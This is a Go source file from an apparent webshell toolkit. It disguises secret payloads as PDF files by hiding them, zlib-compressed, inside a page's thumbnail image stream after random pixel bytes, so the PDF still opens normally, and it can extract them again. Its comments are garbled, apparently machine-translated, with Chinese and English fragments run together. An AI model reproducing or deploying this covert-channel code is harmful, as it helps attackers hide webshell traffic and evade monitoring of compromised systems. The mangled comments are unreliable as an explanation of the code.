package webshell

// disguise_pdf.go — PDF FlateDecode allowdevicechain。
//
// allowdeviceisonecountstructurecompleteof PDF 1.5：Catalog → Pages → Page（containonepage浅灰底）+ twocountflowforimage。
// secrettextby FlateDecode flowofform藏inpageof /Thumb 缩略imageforimagehere：缩略imagedeclaration 16×16 灰degree，
// solvecompressafterfirstis 256 byte像素、紧connect着issecrettext，renderdevicebydeclarationof尺寸readfull 256 bytei.e.stop，
// multipleoutputcomeofsomebyignore——so PDF cancorrectusuallyopen，缩略imagealsowill not花。
//
// putin /Thumb andnotiscontentflowhere，isis了avoidopen「randommachinetwoentermakebywhendo绘imageinstructionparse」guidecause
// 阅readdeviceerrorofissue；doisbyintroduceuseof叶node，structurecheckalsopassedgetgo。

import (
	"bytes"
	"compress/zlib"
	"crypto/rand"
	"errors"
	"fmt"
	"io"
	"regexp"
	"strconv"
)

const (
	pdfThumbW = 16
	pdfThumbH = 16
	// pdfThumbPixels 缩略image像素bytecount（8bit 灰degree）。
	pdfThumbPixels = pdfThumbW * pdfThumbH
)

type pdfDisguise struct{}

func (pdfDisguise) Name() string        { return "pdf" }
func (pdfDisguise) ContentType() string { return "application/pdf" }

func (pdfDisguise) Wrap(secret []byte) ([]byte, error) {
	if len(secret) == 0 {
		return nil, errors.New("pdf: payloadisempty")
	}
	// 缩略image像素 + secrettextonestartcompress：像素israndommachine噪声，保proofsecrettextnotbycanidentifyshapestatefalldisk
	raw := make([]byte, pdfThumbPixels, pdfThumbPixels+len(secret))
	if _, err := rand.Read(raw); err != nil {
		return nil, fmt.Errorf("pdf: generate缩略imagefailed: %w", err)
	}
	raw = append(raw, packSecret(secret)...)

	var comp bytes.Buffer
	zw := zlib.NewWriter(&comp)
	if _, err := zw.Write(raw); err != nil {
		return nil, err
	}
	if err := zw.Close(); err != nil {
		return nil, err
	}
	stream := comp.Bytes()

	// pagecontent：浅灰底 + oneitemtitlethread，letopenwhennot至atfullwhite
	content := "0.95 0.95 0.95 rg\n0 0 612 792 re f\n0.2 0.2 0.2 RG\n1 w\n72 720 m 540 720 l S\n"
	var cbuf bytes.Buffer
	cw := zlib.NewWriter(&cbuf)
	if _, err := cw.Write([]byte(content)); err != nil {
		return nil, err
	}
	if err := cw.Close(); err != nil {
		return nil, err
	}
	contentStream := cbuf.Bytes()

	var buf bytes.Buffer
	buf.WriteString("%PDF-1.5\n%\xe2\xe3\xcf\xd3\n")
	offsets := make([]int, 6) // 1..5 eachforimagestart偏move

	offsets[1] = buf.Len()
	buf.WriteString("1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n")

	offsets[2] = buf.Len()
	buf.WriteString("2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n")

	offsets[3] = buf.Len()
	buf.WriteString("3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] ")
	buf.WriteString("/Resources << >> /Contents 4 0 R /Thumb 5 0 R >>\nendobj\n")

	offsets[4] = buf.Len()
	fmt.Fprintf(&buf, "4 0 obj\n<< /Length %d /Filter /FlateDecode >>\nstream\n", len(contentStream))
	buf.Write(contentStream)
	buf.WriteString("\nendstream\nendobj\n")

	offsets[5] = buf.Len()
	fmt.Fprintf(&buf, "5 0 obj\n<< /Type /XObject /Subtype /Image /Width %d /Height %d /ColorSpace /DeviceGray /BitsPerComponent 8 /Filter /FlateDecode /Length %d >>\nstream\n",
		pdfThumbW, pdfThumbH, len(stream))
	buf.Write(stream)
	buf.WriteString("\nendstream\nendobj\n")

	xref := buf.Len()
	buf.WriteString("xref\n0 6\n")
	buf.WriteString("0000000000 65535 f \n")
	for i := 1; i <= 5; i++ {
		fmt.Fprintf(&buf, "%010d 00000 n \n", offsets[i])
	}
	fmt.Fprintf(&buf, "trailer\n<< /Size 6 /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n", xref)
	return buf.Bytes(), nil
}

var pdfImageObjRe = regexp.MustCompile(`(?s)\d+ 0 obj\s*<<[^>]*?/Subtype\s*/Image[^>]*?/Length\s+(\d+)[^>]*?>>\s*stream\r?\n`)

func (pdfDisguise) Unwrap(container []byte) ([]byte, error) {
	if !bytes.HasPrefix(container, []byte("%PDF-")) {
		return nil, errors.New("pdf: notis PDF allowdevice")
	}
	loc := pdfImageObjRe.FindSubmatchIndex(container)
	if loc == nil {
		return nil, errors.New("pdf: not foundimage像flowforimage")
	}
	length, err := strconv.Atoi(string(container[loc[2]:loc[3]]))
	if err != nil || length <= 0 {
		return nil, errors.New("pdf: flowlengthnonway")
	}
	start := loc[1]
	if start+length > len(container) {
		return nil, errors.New("pdf: flowlength越boundary")
	}
	stream := container[start : start+length]

	zr, err := zlib.NewReader(bytes.NewReader(stream))
	if err != nil {
		return nil, fmt.Errorf("pdf: flowsolvecompressfailed: %w", err)
	}
	defer zr.Close()
	raw, err := io.ReadAll(io.LimitReader(zr, maxDisguiseRaw))
	if err != nil {
		return nil, fmt.Errorf("pdf: readflowfailed: %w", err)
	}
	if len(raw) <= pdfThumbPixels {
		return nil, errors.New("pdf: 缩略image像素ofafternopayload")
	}
	return unpackSecret(raw[pdfThumbPixels:])
}
